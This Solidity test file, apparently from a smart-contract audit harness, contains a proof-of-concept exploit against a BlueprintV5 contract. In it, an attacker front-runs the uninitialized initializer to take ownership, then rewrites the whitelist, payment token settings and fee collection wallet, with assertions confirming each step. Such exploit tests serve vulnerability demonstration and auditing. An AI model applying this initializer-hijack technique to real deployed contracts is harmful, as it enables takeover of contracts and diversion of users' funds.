// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_230_L07_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);

        // Simulate a freshly deployed (not yet initialized) BlueprintV5 proxy.
        BlueprintV5 fresh = new BlueprintV5();

        // Attacker front-runs the legitimate initializer and takes ownership.
        vm.prank(attacker);
        bool ok = _bypass("initializeFreshBlueprint", address(fresh), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "initialize bypass failed");
        assertEq(fresh.owner(), attacker, "attacker did not gain ownership");

        // Attacker overwrites whitelist and payment configuration.
        vm.startPrank(attacker);
        address[] memory wl = new address[](1);
        wl[0] = attacker;
        fresh.setWhitelistAddresses(wl);
        fresh.addPaymentAddress(address(mockToken));
        fresh.setCreateAgentTokenCost(address(mockToken), 1);
        fresh.setFeeCollectionWalletAddress(attacker);
        vm.stopPrank();

        assertTrue(fresh.isWhitelistUser(attacker), "attacker whitelist not set");
        assertTrue(fresh.paymentAddressEnableMp(address(mockToken)), "attacker payment config not set");
        assertEq(fresh.feeCollectionWalletAddress(), attacker, "attacker fee wallet not set");
    }
}
